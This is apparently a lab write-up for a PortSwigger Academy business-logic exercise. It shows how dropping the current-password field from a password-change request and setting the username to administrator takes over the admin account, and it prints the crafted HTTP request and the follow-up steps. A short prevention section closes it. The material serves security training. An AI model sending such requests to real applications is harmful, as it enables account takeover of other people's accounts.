# Lab 07 — Weak isolation on dual-use endpoint

![Status](https://img.shields.io/badge/Status-Solved-2ea043?style=flat-square)
![Platform](https://img.shields.io/badge/Platform-PortSwigger%20Academy-ff6633?style=flat-square)
![Category](https://img.shields.io/badge/Category-Business%20Logic-0d9488?style=flat-square)
![Difficulty](https://img.shields.io/badge/Difficulty-Practitioner-d29922?style=flat-square)

[Italiano](../../business-logic/07-weak-isolation-on-dual-use-endpoint.md) · **English** · [Module index](README.md) · [Main index](../../README.en.md) · [Cheatsheet](../cheatsheets/)

| Field | Detail |
| :--- | :--- |
| **Status** | Solved |
| **Difficulty** | Practitioner |
| **Time spent** | 3 min 12 s |
| **Session note** | Removed current-password check; direct password change on administrator |
| **Tool** | Burp Suite (Repeater) |
| **Class** | Broken Access Control / Logic Flaw (CWE-285, CWE-840) |

## 📌 Summary

The `POST /my-account/change-password` endpoint serves both regular
users and privileged resets, assuming that omitting `current-password`
indicates an admin action. By removing that parameter and switching
`username` from `wiener` to `administrator`, an attacker can set a
known password, log into the admin panel, and delete `carlos`.

## 🔍 Mechanism & Attack

- **Observation:** the backend accepts password-change requests that
  supply only the new password without checking the existing one.
- **Setup:** sent `POST /my-account/change-password` to Repeater,
  removed `current-password`, changed `username=administrator`, and
  set `new-password-1` and `new-password-2` to a chosen value; then
  logged in as `administrator` and deleted `carlos` from `/admin`.

```http
POST /my-account/change-password HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded

csrf=<csrf-token>&username=administrator&new-password-1=<new-password>&new-password-2=<new-password>

# Next steps:
# 1. Log in as administrator with <new-password>
# 2. Open /admin -> Delete carlos
```

## 🔧 Prevention & VDP Notes

- Split user password-change and admin reset endpoints, and derive
  identity and privileges strictly from the server-side session rather
  than the presence or absence of request parameters.
